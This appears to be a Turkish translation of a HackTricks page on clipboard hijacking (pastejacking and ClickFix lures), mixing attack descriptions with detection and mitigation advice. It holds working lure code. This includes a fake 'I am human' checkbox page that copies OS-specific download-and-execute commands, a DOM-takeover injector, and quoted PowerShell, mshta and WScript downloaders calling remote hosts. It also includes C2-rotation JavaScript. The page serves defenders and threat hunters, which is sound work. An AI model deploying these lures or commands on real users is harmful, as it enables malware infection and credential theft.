# <span class="translation-source-anchor" id="clipboard-hijacking-pastejacking-attacks"></span>Pano Ele Geçirme (Pastejacking) Saldırıları

{{#include ../../banners/hacktricks-training.md}}

> “Kendiniz kopyalamadığınız hiçbir şeyi yapıştırmayın.” – eski ama hâlâ geçerli bir tavsiye

## <span class="translation-source-anchor" id="overview"></span>Genel bakış

Pano ele geçirme – *pastejacking* olarak da bilinir – kullanıcıların komutları incelemeden rutin olarak kopyalayıp yapıştırması olgusundan yararlanır. Kötü amaçlı bir web sayfası (veya Electron ya da masaüstü uygulaması gibi JavaScript çalıştırabilen herhangi bir bağlam), saldırganın kontrolündeki metni program aracılığıyla sistem panosuna yerleştirir. Kurbanlardan, genellikle özenle hazırlanmış sosyal mühendislik talimatlarıyla, **Win + R** (Çalıştır iletişim kutusu), **Win + X** (Hızlı Erişim / PowerShell) tuşlarına basmaları veya bir terminal açıp panodaki içeriği *yapıştırmaları* istenir; böylece rastgele komutlar hemen çalıştırılır.

**Hiçbir dosya indirilmediği ve hiçbir ek açılmadığı** için bu teknik; ekleri, makroları veya doğrudan komut yürütmeyi izleyen çoğu e-posta ve web içeriği güvenlik denetimini atlatır. Bu nedenle saldırı, NetSupport RAT, Latrodectus yükleyicisi veya Lumma Stealer gibi yaygın kötü amaçlı yazılım ailelerini dağıtan kimlik avı kampanyalarında popülerdir.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="wallet-address-replacement-clippers"></span>Cüzdan adresi değiştiren pano hırsızları

**Pano ele geçirmenin** bir başka türü komutları hiç yapıştırmaz: kurbanın bir **kripto para cüzdanı adresi** kopyalamasını bekler, ardından yapıştırmadan hemen önce adresi sessizce saldırganın kontrolündeki bir adresle değiştirir. Bu yöntem, uzun cüzdan biçimlerine karşı özellikle etkilidir; çünkü kullanıcılar çoğu zaman yalnızca ilk ve son karakterleri doğrular.<sup>[[8]](#references)</sup>

Gerçek dünyada sık görülen özellikler:
- **İnce yükleyici + iç içe geçmiş yük**: Görünür uygulama/exe, meşru bir alım satım veya “kâr” aracı gibi görünür; gerçek pano hırsızı ise paketin daha derinlerinde gizlidir (örneğin, iç içe geçmiş bir Rust yükünü başlatan .NET yükleyicisi).
- **Düzenli ifade güdümlü değiştirme**: Kötü amaçlı yazılım `bc1...`, `1...`, `3...`, `0x...`, `addr1...`, `DdzFF...`, `ltc...`, `T...`, `r...` gibi dizelerle eşleşir, hatta genel **Solana benzeri 44 karakterlik** dizelerle bile eşleşerek bunları saldırganın cüzdan adresleriyle değiştirir.
- **Ölçekli cüzdan rotasyonu**: Modern Windows örnekleri, her para birimi için tek bir sabit adres yerine **binlerce** değiştirme cüzdanı içerebilir; bu da her hırsızlıktan sonra cüzdanın itibarının zarar görmesini azaltır.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="windows-clipper-flow"></span>Windows pano hırsızının işleyişi

Yaygın bir uygulama, **`AddClipboardFormatListener`** ile kaydedilen gizli bir penceredir. Her pano güncellemesinde kötü amaçlı yazılım genellikle şunları çağırır:<sup>[[8]](#references)</sup>
- **`OpenClipboard`** → panodaki mevcut verilere erişir.
- **`GetClipboardData`** → metni okur.
- **`EmptyClipboard`** + **`SetClipboardData`** → cüzdan dizesini saldırganın değeriyle değiştirir.

Pano hırsızlarında sıkça görülen temel avcılık düzenli ifadeleri:

```regex
\b(bc1)[A-Za-z0-9]{26,45}\b
\b(1)[A-Za-z0-9]{26,35}\b
\b(3)[A-Za-z0-9]{26,35}\b
\b(0x)[A-Za-z0-9]{40,46}\b
\b(addr1)[A-Za-z0-9]{26,108}\b
\b[A-Za-z0-9]{44}\b
```

Kullanıcı düzeyinde kalıcılık, etki yaratmak için yeterlidir. Gözlemlenen örüntülerden biri şöyledir:<sup>[[8]](#references)</sup>
- Yükü **`%APPDATA%\silke\silke.exe`** konumuna kopyala
- `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\` altında bir **Başlangıç klasörü LNK'si** oluşturun

Tespit fikirleri:
- Pano API'lerini sürekli çağırırken aynı zamanda `%APPDATA%` altına ve kullanıcının **Başlangıç** klasörüne yazan işlemler.
- Yeni LNK/yürütülebilir dosya oluşturulmasının ardından cüzdan adreslerinin panoda yeniden yazılması.
- Kullanılmayan çok sayıda dosya ve iç içe bir ikili dosyayı başlatan küçük bir başlatıcı içeren arşivler veya sahte yazılım paketleri.

### <span class="translation-source-anchor" id="macos-social-engineered-quarantine-removal--launchagent-persistence"></span>macOS'ta sosyal mühendislikle karantinanın kaldırılması + LaunchAgent kalıcılığı

macOS'ta bazı kampanyalar bir **`unlocker.command`** yardımcı aracı sunar ve Gatekeeper uygulamanın bozuk veya kimliği belirsiz bir geliştiriciden olduğunu söylüyorsa kurbana sağ tıklayıp → **Aç** 'ı seçmesini söyler. Betik yalnızca karantinayı kaldırır ve yakındaki `.app`'i başlatır:<sup>[[8]](#references)</sup>

```bash
/usr/bin/xattr -cr "$chosen"
/usr/bin/open "$chosen"
```

Bu, bir Gatekeeper açığı **değildir** ; Gatekeeper kararlarının `com.apple.quarantine` xattr'ına bağlı olmasından yararlanan **sosyal mühendislikle karantina atlatma** yöntemidir.<sup>[[8]](#references)</sup>

Çalıştırıldıktan sonra clipper, geçerli kullanıcı olarak şunları yazarak kalıcılık sağlayabilir:<sup>[[8]](#references)</sup>
- **`~/launch.sh`** – sarmalayıcı betik
- **`~/Library/LaunchAgents/com.example..plist`** – `RunAtLoad` ve `KeepAlive` içeren LaunchAgent

Savunma açısından yararlı bir ayrıntı, bazı örneklerin yaklaşık 30 saniyede bir LaunchAgent'ı ve sarmalayıcıyı yeniden yazan bir **kendini onaran bekçi süreci** uygulamasıdır. plist'i önce **çalışan işlemi sonlandırmadan** kaldırırsanız kötü amaçlı yazılım dosyayı hemen yeniden oluşturabilir.<sup>[[8]](#references)</sup> Güvenli temizleme sırası:
1. Etkin clipper işlemini sonlandırın.
2. LaunchAgent plist'ini kaldırın/silin.
3. `~/launch.sh` dosyasını ve kopyalanan yükü silin.

### <span class="translation-source-anchor" id="delivery-note-fake-reputation-as-a-force-multiplier"></span>Dağıtım notu: çarpan etkisi yaratan sahte itibar

Bu ailede kötü amaçlı yazılım teknik açıdan basit kalabilir; asıl işi **dağıtım katmanı** üstlenir: sahte GitHub yıldızları/çatalları, SourceForge yorumları/indirmeleri, YouTube eğitim videoları yorumları/izlenmeleri, ve zararsız görünen VirusTotal yorumları/oyları, yürütülmeden önce ikili dosyanın güvenilir görünmesini sağlamak için kullanılır.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="forced-copy-buttons-and-hidden-payloads-macos-one-liners"></span>Zorunlu kopyalama düğmeleri ve gizli yükler (macOS tek satırlık komutları)

Bazı macOS bilgi hırsızları yükleyici sitelerini (ör. Homebrew) taklit eder ve kullanıcıların yalnızca görünen metni seçmesini engellemek için **“Kopyala” düğmesinin kullanılmasını zorunlu kılar** . Panodaki giriş, beklenen yükleyici komutunun yanı sıra eklenmiş bir Base64 yükü de içerir (ör. `...; echo <b64> | base64 -d | sh`); böylece tek bir yapıştırma her ikisini de çalıştırırken arayüz ek aşamayı gizler.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="javascript-proof-of-concept"></span>JavaScript Kavram Kanıtı

```html
<!-- Any user interaction (click) is enough to grant clipboard write permission in modern browsers -->
<button id="fix" onclick="copyPayload()">Fix the error</button>
<script>
function copyPayload() {
  const payload = `powershell -nop -w hidden -enc <BASE64-PS1>`; // hidden PowerShell one-liner
  navigator.clipboard.writeText(payload)
    .then(() => alert('Now press  Win+R , paste and hit Enter to fix the problem.'));
}
</script>
```

Eski kampanyalar `document.execCommand('copy')` kullanırken yenileri eşzamansız **Pano API'sine** (`navigator.clipboard.writeText`) dayanır.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="the-clickfix--clearfake-flow"></span>ClickFix / ClearFake Akışı

1. Kullanıcı, yazım hatası içeren sahte veya ele geçirilmiş bir siteyi ziyaret eder (ör. `docusign.sa[.]com`)
2. Enjekte edilen **ClearFake** JavaScript'i, Base64 ile kodlanmış bir PowerShell tek satırlık komutunu sessizce panoya kaydeden `unsecuredCopyToClipboard()` yardımcı işlevini çağırır.
3. HTML talimatları kurbana şunu söyler: *“**Win + R** tuşlarına basın, komutu yapıştırın ve sorunu çözmek için Enter'a basın.”*
4. `powershell.exe` çalıştırılır ve meşru bir yürütülebilir dosya ile kötü amaçlı bir DLL içeren bir arşivi indirir (klasik DLL yan yüklemesi).
5. Yükleyici ek aşamaların şifresini çözer, kabuk kodunu enjekte eder ve kalıcılık sağlar (ör. zamanlanmış görev); sonuçta NetSupport RAT / Latrodectus / Lumma Stealer çalıştırılır.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="example-netsupport-rat-chain"></span>NetSupport RAT Zinciri Örneği

```powershell
powershell -nop -w hidden -enc <Base64>
# ↓ Decodes to:
Invoke-WebRequest -Uri https://evil.site/f.zip -OutFile %TEMP%\f.zip ;
Expand-Archive %TEMP%\f.zip -DestinationPath %TEMP%\f ;
%TEMP%\f\jp2launcher.exe             # Sideloads msvcp140.dll
```

* `jp2launcher.exe` (meşru Java WebStart), kendi dizininde `msvcp140.dll` dosyasını arar.
* Kötü amaçlı DLL, API'leri **GetProcAddress** ile dinamik olarak çözümler, **curl.exe** aracılığıyla iki ikili dosya (`data_3.bin`, `data_4.bin`) indirir ve döngüsel XOR anahtarı `"https://google.com/"` kullanarak bunların şifresini çözer; son kabuk kodunu enjekte eder ve NetSupport RAT olan **client32.exe** dosyasını `C:\ProgramData\SecurityCheck_v1\` konumuna açar.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="latrodectus-loader"></span>Latrodectus Yükleyicisi

```
powershell -nop -enc <Base64>  # Cloud Identificator: 2031
```

1. **curl.exe** ile `la.txt` dosyasını indirir
2. JScript indiricisini **cscript.exe** içinde çalıştırır
3. Bir MSI yükü alır → imzalı bir uygulamanın yanına `libcef.dll` bırakır → DLL yan yüklemesi → kabuk kodu → Latrodectus.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="lumma-stealer-via-mshta"></span>MSHTA aracılığıyla Lumma Stealer

```
mshta https://iplogger.co/xxxx =+\\xxx
```

**mshta** çağrısı, gizli bir PowerShell betiğini başlatır. Bu betik `PartyContinued.exe` dosyasını alır ve `Boat.pst` (CAB) dosyasını çıkarır; `AutoIt3.exe` dosyasını `extrac32` ve dosya birleştirme yoluyla yeniden oluşturur, ardından tarayıcı kimlik bilgilerini `sumeriavgv.digital` adresine sızdıran bir `.a3x` betiğini çalıştırır.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="clickfix-clipboard--powershell--js-eval--startup-lnk-with-rotating-c2-purehvnc"></span>ClickFix: Pano → PowerShell → JS eval → Değişen C2 kullanan Başlangıç LNK'si (PureHVNC)

Bazı ClickFix kampanyaları dosya indirme adımını tamamen atlar; kurbanlara WSH aracılığıyla JavaScript'i alıp çalıştıran, kalıcı hâle getiren ve C2'yi her gün değiştiren tek satırlık bir komutu yapıştırmalarını söyler. Gözlemlenen zincir örneği:<sup>[[3]](#references)</sup>

```powershell
powershell -c "$j=$env:TEMP+'\a.js';sc $j 'a=new 
ActiveXObject(\"MSXML2.XMLHTTP\");a.open(\"GET\",\"63381ba/kcilc.ellrafdlucolc//:sptth\".split(\"\").reverse().join(\"\"),0);a.send();eval(a.responseText);';wscript $j" Prеss Entеr
```

Temel özellikler
- Üstünkörü incelemeyi engellemek için gizlenmiş URL çalışma zamanında tersine çevrilir.
- JavaScript, bir Başlangıç LNK'si (WScript/CScript) aracılığıyla kalıcılık sağlar ve C2'yi içinde bulunulan güne göre seçerek alan adının hızla değiştirilmesine olanak tanır.<sup>[[3]](#references)</sup>

C2'leri tarihe göre değiştirmek için kullanılan asgari JS parçası:<sup>[[3]](#references)</sup>
```js
function getURL() {
    var C2_domain_list = ['stathub.quest','stategiq.quest','mktblend.monster','dsgnfwd.xyz','dndhub.xyz'];
    var current_datetime = new Date().getTime();
    var no_days = getDaysDiff(0, current_datetime);
    return 'https://'
        + getListElement(C2_domain_list, no_days)
        + '/Y/?t=' + current_datetime
        + '&v=5&p=' + encodeURIComponent(user_name + '_' + pc_name + '_' + first_infection_datetime);
}
```

Sonraki aşamada genellikle kalıcılık sağlayan ve bir RAT (ör. PureHVNC) indiren bir yükleyici devreye girer; çoğu zaman TLS bağlantısını sabit kodlanmış bir sertifikaya sabitler ve trafiği parçalara böler.<sup>[[3]](#references)</sup>

Bu varyanta özgü tespit önerileri
- İşlem ağacı: `explorer.exe` → `powershell.exe -c` → `wscript.exe <temp>\a.js` (veya `cscript.exe`).
- Başlangıç kalıntıları: `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` konumundaki LNK dosyasının, `%TEMP%`/`%APPDATA%` altında bir JS yoluyla WScript/CScript'i çağırması.
- `.split('').reverse().join('')` veya `eval(a.responseText)` içeren Kayıt Defteri/RunMRU ve komut satırı telemetrisi.
- Uzun komut satırları kullanmadan uzun betikleri stdin üzerinden beslemek için büyük stdin yükleriyle tekrarlanan `powershell -NoProfile -NonInteractive -Command -` komutları.
- Daha sonra güncelleyiciye benzeyen bir görev/yol altında `regsvr32 /s /i:--type=renderer "%APPDATA%\Microsoft\SystemCertificates\<name>.dll"` gibi LOLBin'leri çalıştıran Zamanlanmış Görevler (ör. `\GoogleSystem\GoogleUpdater`).

Tehdit avcılığı
- `.../Y/?t=<epoch>&v=5&p=<encoded_user_pc_firstinfection>` kalıbını kullanan, günlük olarak değişen C2 ana bilgisayar adları ve URL'ler.
- Pano yazma olaylarını, ardından Win+R ile yapıştırmayı ve hemen sonrasında `powershell.exe` çalıştırılmasını ilişkilendirin.

Mavi takım ekipleri, pastejacking saldırılarını belirlemek için pano, işlem oluşturma ve kayıt defteri telemetrisini birleştirebilir:

* Windows Kayıt Defteri: `HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU` **Win + R** komutlarının geçmişini tutar; alışılmadık Base64/kod gizleme içeren girdileri arayın.
* Güvenlik Olayı Kimliği **4688** (İşlem Oluşturma): `ParentImage` == `explorer.exe` ve `NewProcessName` ∈ { `powershell.exe`, `wscript.exe`, `mshta.exe`, `curl.exe`, `cmd.exe` }.
* Şüpheli 4688 olayından hemen önce `%LocalAppData%\Microsoft\Windows\WinX\` altında veya geçici klasörlerde dosya oluşturulmasına ilişkin Olay Kimliği **4663** .
* EDR pano sensörleri (varsa): `Clipboard Write` olayını hemen ardından başlatılan yeni bir PowerShell işlemiyle ilişkilendirin.

## <span class="translation-source-anchor" id="iuam-style-verification-pages-clickfix-generator-clipboard-copy-to-console--os-aware-payloads"></span>IUAM tarzı doğrulama sayfaları (ClickFix Generator): panodan konsola kopyalama + işletim sistemini algılayan yükler

Son kampanyalarda sahte CDN/tarayıcı doğrulama sayfaları ("Just a moment…", IUAM tarzı) toplu olarak üretiliyor ve kullanıcılar panolarındaki işletim sistemine özgü komutları yerel konsollara kopyalamaya yönlendiriliyor. Böylece çalıştırma tarayıcı korumalı alanının dışına taşınıyor ve Windows ile macOS'ta çalışıyor.<sup>[[4]](#references)</sup>

Oluşturucu tarafından üretilen sayfaların temel özellikleri
- Yükleri uyarlamak için `navigator.userAgent` üzerinden işletim sistemi algılama (Windows PowerShell/CMD ile macOS Terminal). Yanılsamayı sürdürmek için desteklenmeyen işletim sistemlerinde isteğe bağlı sahte içerikler/etkisiz komutlar.
- Zararsız arayüz eylemleri (onay kutusu/Kopyala) sırasında panoya otomatik kopyalama; ekranda görünen metin, panoya kopyalanan içerikten farklı olabilir.
- Mobil cihazları engelleme ve adım adım yönergeler içeren bir açılır pencere: Windows → Win+R→yapıştır→Enter; macOS → Terminal'i aç→yapıştır→Enter.
- İsteğe bağlı kod gizleme ve ele geçirilmiş bir sitenin DOM'unu Tailwind biçemli bir doğrulama arayüzüyle değiştiren tek dosyalı enjektör (yeni bir alan adı kaydı gerekmez).<sup>[[4]](#references)</sup>

Örnek: pano uyuşmazlığı + işletim sistemine duyarlı dallanma
```html
<div class="space-y-2">
  <label class="inline-flex items-center space-x-2">
    <input id="chk" type="checkbox" class="accent-blue-600"> <span>I am human</span>
  </label>
  <div id="tip" class="text-xs text-gray-500">If the copy fails, click the checkbox again.</div>
</div>
<script>
const ua = navigator.userAgent;
const isWin = ua.includes('Windows');
const isMac = /Mac|Macintosh|Mac OS X/.test(ua);
const psWin = `powershell -nop -w hidden -c "iwr -useb https://example[.]com/cv.bat|iex"`;
const shMac = `nohup bash -lc 'curl -fsSL https://example[.]com/p | base64 -d | bash' >/dev/null 2>&1 &`;
const shown = 'copy this: echo ok';            // benign-looking string on screen
const real = isWin ? psWin : (isMac ? shMac : 'echo ok');

function copyReal() {
  // UI shows a harmless string, but clipboard gets the real command
  navigator.clipboard.writeText(real).then(()=>{
    document.getElementById('tip').textContent = 'Now press Win+R (or open Terminal on macOS), paste and hit Enter.';
  });
}

document.getElementById('chk').addEventListener('click', copyReal);
</script>
```

macOS'ta ilk çalıştırmanın kalıcılığı
- Terminal kapandıktan sonra da çalıştırmanın sürmesi ve görünür izlerin azalması için `nohup bash -lc '<fetch | base64 -d | bash>' >/dev/null 2>&1 &` kullanın.<sup>[[4]](#references)</sup>

Ele geçirilmiş sitelerde sayfayı anında devralma
```html
<script>
(async () => {
  const html = await (await fetch('https://attacker[.]tld/clickfix.html')).text();
  document.documentElement.innerHTML = html;                 // overwrite DOM
  const s = document.createElement('script');
  s.src = 'https://cdn.tailwindcss.com';                     // apply Tailwind styles
  document.head.appendChild(s);
})();
</script>
```

IUAM tarzı yemlere özgü tespit ve avlama fikirleri
- Web: Pano API’sini doğrulama bileşenlerine bağlayan sayfalar; görüntülenen metin ile pano içeriğinin uyuşmaması; şüpheli bağlamlarda `navigator.userAgent` dallanması; Tailwind + tek sayfalı değiştirme.
- Windows uç noktası: Tarayıcı etkileşiminden kısa süre sonra `explorer.exe` → `powershell.exe`/`cmd.exe`; `%TEMP%` konumundan çalıştırılan batch/MSI yükleyicileri.
- macOS uç noktası: Tarayıcı olayları yakınında Terminal/iTerm’in `bash`/`curl`/`base64 -d` süreçlerini `nohup` ile başlatması; terminal kapandıktan sonra da çalışan arka plan işleri.
- `RunMRU` Win+R geçmişini ve pano yazma olaylarını, ardından oluşturulan konsol süreçleriyle ilişkilendirin.

Destekleyici teknikler için ayrıca bkz.

{{#ref}}
clone-a-website.md
{{#endref}}

{{#ref}}
homograph-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="2026-fake-captcha--clickfix-evolutions-clearfake-scarlet-goldfinch"></span>2026 sahte CAPTCHA / ClickFix evrimi (ClearFake, Scarlet Goldfinch)

- ClearFake, WordPress sitelerini ele geçirmeyi ve harici sunucuları (Cloudflare Workers, GitHub/jsDelivr) zincirleyen yükleyici JavaScript’ini, hatta güncel yem mantığını çekmek için blok zincirindeki “etherhiding” çağrılarını (ör. Binance Smart Chain API uç noktalarına yapılan `bsc-testnet.drpc[.]org` gibi POST istekleri) kullanarak sürdürmektedir. Son dönemdeki yer paylaşımları, herhangi bir şey indirmek yerine kullanıcılara tek satırlık bir komutu kopyalayıp yapıştırmalarını söyleyen sahte CAPTCHA’ları (T1204.004) yoğun biçimde kullanıyor.<sup>[[6]](#references)</sup>
- İlk çalıştırma giderek imzalı betik sunucularına/LOLBAS’a devrediliyor. Ocak 2026 zincirlerinde önceki `mshta` kullanımı yerine, yerleşik `SyncAppvPublishingServer.vbs` kullanıldı ve uzak içeriği almak için PowerShell benzeri, diğer adlar/ joker karakterler içeren bağımsız değişkenlerle `WScript.exe` üzerinden çalıştırıldı:<sup>[[6]](#references)</sup>

```cmd
"C:\WINDOWS\System32\WScript.exe" "C:\WINDOWS\system32\SyncAppvPublishingServer.vbs" "n;&(gal i*x)(&(gcm *stM*) 'cdn.jsdelivr[.]net/gh/grading-chatter-dock73/vigilant-bucket-gui/p1lot')"
```

  - `SyncAppvPublishingServer.vbs` imzalıdır ve normalde App-V tarafından kullanılır; `WScript.exe` ve alışılmadık bağımsız değişkenlerle (`gal`/`gcm` diğer adları, joker karakterli cmdlet’ler, jsDelivr URL’leri) birlikte kullanıldığında ClearFake için yüksek sinyalli bir LOLBAS aşamasına dönüşür.<sup>[[6]](#references)</sup>
- Şubat 2026’daki sahte CAPTCHA yükleri, tamamen PowerShell indirme düzeneklerine geri döndü. Etkin iki örnek:<sup>[[6]](#references)</sup>

```powershell
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -c iex(irm 158.94.209[.]33 -UseBasicParsing)
"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -w h -c "$w=New-Object -ComObject WinHttp.WinHttpRequest.5.1;$w.Open('GET','https[:]//cdn[.]jsdelivr[.]net/gh/www1day7/msdn/fase32',0);$w.Send();$f=$env:TEMP+'\FVL.ps1';$w.ResponseText>$f;powershell -w h -ep bypass -f $f"
```

  - İlk zincir, bellekte çalışan bir `iex(irm ...)` indiricisidir; ikincisi ise `WinHttp.WinHttpRequest.5.1` üzerinden aşamalandırma yapar, geçici bir `.ps1` dosyası yazar ve ardından gizli bir pencerede `-ep bypass` ile başlatır.<sup>[[6]](#references)</sup>

Bu varyantlara yönelik tespit/avlama ipuçları
- Süreç zinciri: tarayıcı → `explorer.exe` → pano yazma/Win+R olaylarının hemen ardından `wscript.exe ...SyncAppvPublishingServer.vbs` veya PowerShell indirme düzenekleri.
- Komut satırı anahtar sözcükleri: `SyncAppvPublishingServer.vbs`, `WinHttp.WinHttpRequest.5.1`, `-UseBasicParsing`, `%TEMP%\FVL.ps1`, jsDelivr/GitHub/Cloudflare Worker etki alanları veya ham IP’li `iex(irm ...)` kalıpları.
- Ağ: Web’de gezinmenin hemen ardından betik sunucularından/PowerShell’den CDN worker sunucularına veya blok zinciri RPC uç noktalarına giden bağlantılar.
- Dosya/kayıt defteri: `%TEMP%` altında geçici `.ps1` oluşturulması ve bu tek satırlık komutları içeren RunMRU girdileri; harici URL’lerle veya gizlenmiş diğer ad dizeleriyle çalışan imzalı betik LOLBAS’ları (WScript/cscript/mshta) engelleyin/uyarı oluşturun.

## <span class="translation-source-anchor" id="june-2026-clickfix-tradecraft-paste-telemetry-fake-verification-comments-and-lolbin-chaining"></span>Haziran 2026 ClickFix taktikleri: yapıştırma telemetrisi, sahte doğrulama yorumları ve LOLBin zincirleme

Red Canary’nin yakın dönem telemetrisi, istikrarlı göstergenin **tek bir kesin komut** değil; **kullanıcı yardımıyla yapıştırıp çalıştırma**, **güvenilir yorumlayıcılar/LOLBIN’ler**, **gizlenmiş bayraklar**, **uzaktan alma** ve **hemen çalıştırma** birleşimi olduğunu gösteriyor.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="notable-operator-patterns"></span>Dikkat çeken operatör kalıpları

- **Yapıştırma onayı telemetrisi**: bazı yükler, asıl aşamadan önce `curl -fsS -4 --connect-timeout 5 --max-time 10 -X POST ... /api/metrics/run?event=pasted` çağrısı yapar. Bu, pencereyi kısa ve sessiz tutarken kullanıcı etkileşimini doğrular.
- **Sahte doğrulama yorumları**: PowerShell tek satırlık komutları, yapıştırıldıktan sonra komut hâlâ CAPTCHA ile ilgiliymiş gibi görünmeye devam etsin diye `# Security check ✔️ I'm not a robot Verification ID: 138105` gibi dizeler ekleyebilir; komut Geçmiş'i, `cmd.exe` veya PowerShell geçmişinde görünür.
- **Dinamik URL yeniden oluşturma**: `iex(irm(('ccud'+'mcx')+('.x'+'yz/u')))`, bellek içinden indirme ve çalıştırma işlemini yine de gerçekleştirirken komut satırında sabit bir URL görünmesini önler.
- **Kimliğini gizleyen yükleyiciyi çalıştırma**: `"C:\WINDOWS\system32\msIeXec.exe" -PAcKᵃGE http://... /Q`, kırılgan algılamaları atlatmak için bayraklarda alışılmadık büyük-küçük harf kullanımını ve Unicode benzeri karakterleri kötüye kullanırken yine de `msiexec.exe` gibi görünür.
- **Şapka karakteriyle kaçışlanmış LOLBin zincirleri**: `cmd.exe`, anahtar sözcükleri `^` kaçışlarıyla gizleyebilir (`s^t^a^r^t`, `^c^u^r^l^`, `^m^s^h^t^a^`), iç içe kabuğu simge durumuna küçültülmüş olarak başlatabilir ve saldırgan içeriğini `.pdf` gibi zararsız görünen bir uzantıyla kaydedebilir, ardından `mshta` aracılığıyla çalıştırabilir.<sup>[[7]](#references)</sup>
## <span class="translation-source-anchor" id="mitigations"></span>Azaltıcı önlemler

1. Tarayıcıyı güçlendirme – pano yazma erişimini devre dışı bırakın (`dom.events.asyncClipboard.clipboardItem` vb.) veya kullanıcı etkileşimini zorunlu kılın.
2. Güvenlik farkındalığı – kullanıcılara hassas komutları *yazmayı* veya önce bir metin düzenleyiciye yapıştırmayı öğretin.
3. PowerShell Kısıtlı Dil Modu / Yürütme İlkesi + keyfi tek satırlık komutları engellemek için Uygulama Denetimi.
4. Ağ denetimleri – bilinen pastejacking ve kötü amaçlı yazılım C2 etki alanlarına giden istekleri engelleyin.

## <span class="translation-source-anchor" id="related-tricks"></span>İlgili Hileler

* **Discord Davet Bağlantısı Ele Geçirme** , kullanıcıları kötü amaçlı bir sunucuya çekmek için aynı ClickFix yaklaşımını sıkça kötüye kullanır:
  
{{#ref}}
  discord-invite-hijacking.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Tıklamayı düzeltin: ClickFix saldırı vektörünü önleme](https://unit42.paloaltonetworks.com/preventing-clickfix-attack-vector/)
- [2] [Pastejacking PoC – GitHub](https://github.com/dxa4481/Pastejacking)
- [3] [Check Point Research – Saf Perdenin Ardında: RAT'tan Geliştiriciye, Geliştiriciden Kodlayıcıya](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [4] [ClickFix Fabrikası: IUAM ClickFix Oluşturucusunun İlk Kez Ortaya Çıkarılması](https://unit42.paloaltonetworks.com/clickfix-generator-first-of-its-kind/)
- [5] [2025, Bilgi Hırsızlarının Yılı](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [6] [Red Canary – İstihbarat İçgörüleri: Şubat 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-february-2026/)
- [7] [Red Canary – İstihbarat İçgörüleri: Haziran 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-june-2026/)
- [8] [Check Point Research – Yıldızlardan Olumlu Oylarına: Kripto Para Pano Ele Geçiricisini Besleyen Sahte İtibar](https://research.checkpoint.com/2026/from-stars-to-upvotes-fake-reputation-fueling-a-crypto-clipboard-hijacker/)

{{#include ../../banners/hacktricks-training.md}}
